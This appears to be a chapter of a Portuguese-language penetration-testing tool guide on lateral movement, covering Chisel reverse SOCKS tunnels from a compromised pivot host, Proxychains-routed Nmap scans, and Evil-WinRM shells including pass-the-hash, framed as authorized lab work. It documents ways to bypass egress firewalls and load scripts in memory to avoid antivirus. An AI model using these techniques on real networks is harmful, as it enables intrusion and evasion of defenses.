---
description: "Ferramentas para pivoting, tunelamento, movimentação lateral e acesso remoto em ambientes autorizados."
---

# 7. Movimentação Lateral e Persistência

Com privilégios elevados estabelecidos em um ponto de apoio (*foothold*), esta fase concentra-se em expandir o alcance do comprometimento através de segmentos de rede internos inacessíveis diretamente, bem como em garantir mecanismos de acesso remoto duradouros. O foco técnico recai sobre o tunelamento de tráfego, o roteamento de ferramentas ofensivas através de hosts pivô e o estabelecimento de canais de acesso persistentes.

| Ferramenta | Para que serve | Destaca-se em | Interface | Licença | No Kali |
| --- | --- | --- | --- | --- | --- |
| [Chisel](#71-chisel) | Criar túneis TCP e UDP sobre HTTP entre duas máquinas. | Alcançar segmentos internos a partir de um host pivô; escopo: tunelamento TCP/UDP sobre HTTP/WebSocket | Terminal | Livre (MIT) | [Instalação avulsa](#71-chisel) |
| [Proxychains-ng](#72-proxychains) | Fazer programas sem suporte a *proxy* usarem um ou mais *proxies*. | Rotear ferramentas sem suporte nativo a *proxy*; escopo: redirecionamento de conexões por cadeia de *proxies* | Terminal | Livre (GPL-2.0) | Já vem instalada |
| [Evil-WinRM](#73-evil-winrm) | Acessar e administrar remotamente máquinas Windows pelo protocolo WinRM. | Acesso interativo a hosts Windows; escopo: *Shell* remota via WinRM (portas 5985/5986) | Terminal | Livre (LGPL-3.0) | Já vem instalada |

## 7.1 Chisel — v1.11.8 { #71-chisel }

<span class="tool-tag">rede</span> <span class="tool-tag">terminal</span>

**Para que serve:** Criar túneis TCP e UDP sobre HTTP entre duas máquinas.

| Ficha rápida | |
| --- | --- |
| Interface | Terminal |
| Licença | Livre (MIT) |
| Sistemas | Linux, Windows, macOS e FreeBSD |
| No Kali | Instalação avulsa (pacote `chisel`) |
| Site oficial | [github.com/jpillora/chisel](https://github.com/jpillora/chisel) |
| Documentação | [README do projeto](https://github.com/jpillora/chisel#readme) |

!!! info "Instalação avulsa: não vem por padrão no Kali"

    1. Atualize a lista de pacotes e instale:

        ```bash
        sudo apt update
        sudo apt install -y chisel
        ```

    2. Confira a instalação:

        ```bash
        chisel --version
        ```

    O pacote `chisel-common-binaries` reúne binários prontos para outros sistemas.

    Fonte: [kali.org/tools/chisel](https://www.kali.org/tools/chisel/).

??? info "Como funciona"

    O Chisel é uma ferramenta de tunelamento TCP/UDP rápida, desenvolvida em Go e compilada como um binário estático único (sem dependências externas), projetada para estabelecer túneis criptografados sobre HTTP/WebSocket entre um cliente e um servidor.

    Em baixo nível, a ferramenta opera em uma arquitetura cliente-servidor: uma instância atua como servidor (tipicamente na máquina do atacante, expondo uma porta de escuta), enquanto a outra atua como cliente (executada no *host* pivô comprometido), estabelecendo uma conexão *outbound* multiplexada sobre uma única sessão SSH encapsulada dentro de WebSocket.

    Essa característica é criticamente relevante em ambientes corporativos, pois o tráfego de tunelamento se assemelha a tráfego HTTP/HTTPS legítimo, contornando *firewalls* de saída (*egress filtering*) que tipicamente bloqueiam apenas portas não convencionais, ao mesmo tempo em que multiplexa múltiplos túneis lógicos (*forward* e *reverse*) sobre essa única conexão física.

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Túnel reverso | Alcançar serviços de uma rede interna com conexão iniciada por dentro dela. |
| Túnel direto | Levar uma porta local até um serviço remoto. |
| Vários túneis em uma conexão | Manter vários redirecionamentos com uma única conexão TCP. |
| Transporte sobre HTTP | Funcionar em redes em que só há tráfego web. |
| *Proxy* SOCKS5 | Encaminhar outras ferramentas pelo túnel. |

**Escolha quando:** precisar criar um túnel entre duas máquinas.

**Prefira outra quando:** já tiver um *proxy* e só precisar que um programa o use: use o [ProxyChains-NG](#72-proxychains).

**Atenção:** Contorna *firewalls* de saída; mantenha apenas durante o teste autorizado.

**Sintaxe e Comandos Principais:**

```bash
# Inicialização do servidor Chisel na máquina atacante (com suporte a criação de proxy SOCKS5 pelo cliente)
chisel server -p [porta_de_escuta] --reverse

# Conexão do cliente (executado no host pivô comprometido) estabelecendo um proxy SOCKS5 reverso
chisel client [IP_atacante]:[porta_de_escuta] R:socks

# Tunelamento direto (forward) de uma porta interna específica de um segundo host para a máquina atacante
chisel client [IP_atacante]:[porta_de_escuta] [porta_local]:[IP_interno]:[porta_remota]
```

**Exemplo de uso:**

**Situação:** Criar, entre duas máquinas do seu laboratório, um *proxy* SOCKS5 para alcançar uma rede interna de testes.

```bash
# Na máquina que oferece o proxy
chisel server -p 8000 --reverse

# Na máquina que está na rede interna
chisel client 203.0.113.50:8000 R:socks
```

**O que observar:** O servidor registra a sessão aberta e passa a oferecer um *proxy* SOCKS5 local em `127.0.0.1:1080`.

## 7.2 Proxychains — v4.17 (proxychains-ng) { #72-proxychains }

<span class="tool-tag">rede</span> <span class="tool-tag">terminal</span>

**Para que serve:** Fazer programas sem suporte a *proxy* usarem um ou mais *proxies*.

| Ficha rápida | |
| --- | --- |
| Interface | Terminal |
| Licença | Livre (GPL-2.0) |
| Sistemas | Linux, BSD, macOS e Haiku |
| No Kali | Já vem instalada (pacote `proxychains4`) |
| Site oficial | [github.com/rofl0r/proxychains-ng](https://github.com/rofl0r/proxychains-ng) |
| Documentação | [README do projeto](https://github.com/rofl0r/proxychains-ng#readme) |

??? info "Como funciona"

    O Proxychains é um utilitário que força o redirecionamento (*hijacking*) das chamadas de rede de qualquer aplicação para uma cadeia de *proxies* configurados (SOCKS4, SOCKS5 ou HTTP), sem exigir que a aplicação alvo possua suporte nativo a *proxy*. Em baixo nível, a ferramenta opera através da técnica de *interceptação dinâmica de biblioteca* (*LD_PRELOAD* em sistemas Linux), injetando sua própria biblioteca compartilhada (libproxychains) antes da execução do programa.

    Essa biblioteca sobrescreve (*hook*) as chamadas de sistema padrão de rede (como connect()), redirecionando de forma transparente todo o tráfego TCP originalmente destinado a um socket direto através da cadeia de *proxies* definida no arquivo de configuração, permitindo o uso irrestrito de ferramentas como Nmap ou NetExec através de túneis previamente estabelecidos (ex: via Chisel ou SSH).

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Redirecionamento transparente | Fazer programas sem suporte a *proxy* usarem um. |
| Encadeamento | Passar por vários *proxies* em sequência. |
| Três modos de cadeia | Escolher como tratar *proxies* fora do ar e a ordem de uso. |
| Integração com SOCKS5 | Usar túneis criados por outras ferramentas, como Chisel, SSH e Ligolo-ng. |

**Escolha quando:** um programa não tiver suporte próprio a *proxy*.

**Prefira outra quando:** precisar criar o túnel: use o [Chisel](#71-chisel).

**Atenção:** Depende de um *proxy* já estabelecido, como um túnel SOCKS5.

**Sintaxe e Comandos Principais:**

```bash
# Edição do arquivo de configuração para adicionar o proxy SOCKS5 estabelecido (ex: via túnel Chisel/SSH)
nano /etc/proxychains4.conf

# Adicionar ao final do arquivo: socks5 127.0.0.1 1080
# Execução de qualquer comando/ferramenta roteando seu tráfego através da cadeia de proxies configurada
proxychains [comando_e_argumentos_da_ferramenta]

# Exemplo de varredura de portas roteada através do proxy, contra a rede interna alcançada via pivot
proxychains nmap -sT -Pn [bloco_IP_interno_ou_CIDR]
```

**Exemplo de uso:**

**Situação:** Com um *proxy* SOCKS5 do seu laboratório configurado em `/etc/proxychains4.conf`, verificar as portas de uma máquina de testes.

```bash
proxychains nmap -sT -Pn 192.168.20.10
```

**O que observar:** Cada conexão aparece em uma linha com a cadeia de *proxies* usada, seguida do resultado normal do Nmap.

## 7.3 Evil-WinRM — v3.9 { #73-evil-winrm }

<span class="tool-tag">windows</span> <span class="tool-tag">rede</span> <span class="tool-tag">terminal</span>

**Para que serve:** Acessar e administrar remotamente máquinas Windows pelo protocolo WinRM.

| Ficha rápida | |
| --- | --- |
| Interface | Terminal |
| Licença | Livre (LGPL-3.0) |
| Sistemas | Linux e Windows |
| No Kali | Já vem instalada (pacote `evil-winrm`) |
| Site oficial | [github.com/Hackplayers/evil-winrm](https://github.com/Hackplayers/evil-winrm) |
| Documentação | [README do projeto](https://github.com/Hackplayers/evil-winrm#readme) |

??? info "Como funciona"

    O Evil-WinRM é um cliente ofensivo em Ruby para o protocolo *Windows Remote Management* (WinRM), que implementa o padrão WS-Management sobre HTTP/HTTPS (portas 5985/5986) para estabelecer sessões de *shell* remota interativa e completa em sistemas Windows, análoga a uma sessão PowerShell legítima e nativa do sistema operacional alvo.

    Em baixo nível, a ferramenta autentica-se via NTLM ou Kerberos (com suporte nativo a *hashes* NTLM para *Pass-the-Hash*, eliminando a necessidade de senha em texto claro) e, uma vez estabelecida a sessão, opera como um cliente WinRM completo, permitindo não apenas a execução de comandos remotos, mas também a carga dinâmica de *scripts* e módulos PowerShell diretamente na memória do processo remoto (*in-memory loading*), evitando a gravação de artefatos maliciosos em disco e a consequente detecção por soluções de *antivírus* baseadas em assinatura de arquivo.

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| *Shell* interativo | Administrar uma máquina Windows pelo terminal, com histórico e autocompletar. |
| Autenticação flexível | Conectar com senha, *hash* NTLM ou Kerberos. |
| Carregamento de *scripts* | Usar *scripts* PowerShell na sessão remota sem copiá-los antes. |
| Transferência de arquivos | Enviar e baixar arquivos pela própria sessão. |
| Políticas de execução | Avaliar se as restrições a *scripts* PowerShell são efetivas. |

**Escolha quando:** precisar de um terminal remoto em uma máquina Windows com WinRM.

**Prefira outra quando:** precisar verificar várias máquinas de uma vez: use o [NetExec](05-exploracao-servicos-bancos-dados.md#54-netexec-nxc).

**Atenção:** Exige credenciais válidas e WinRM habilitado no alvo.

**Sintaxe e Comandos Principais:**

```bash
# Conexão autenticada via senha em texto claro
evil-winrm -i [IP_do_alvo] -u [usuario] -p [senha]

# Conexão autenticada via hash NTLM (Pass-the-Hash), sem necessidade da senha em texto claro
evil-winrm -i [IP_do_alvo] -u [usuario] -H [hash_ntlm]

# Conexão especificando um diretório local para facilitar o upload/download de scripts e ferramentas
evil-winrm -i [IP_do_alvo] -u [usuario] -p [senha] -s [diretorio_local_de_scripts]

# Dentro da sessão: carregamento de um script PowerShell diretamente em memória
menu
```

**Exemplo de uso:**

**Situação:** Abrir um terminal remoto em uma máquina Windows do seu laboratório, com WinRM habilitado e uma conta de teste.

```bash
evil-winrm -i 192.168.56.20 -u aluno -p 'SenhaDeTeste'
```

**O que observar:** O *prompt* passa a mostrar `*Evil-WinRM* PS` e o diretório do usuário, indicando que os comandos são executados na máquina remota.
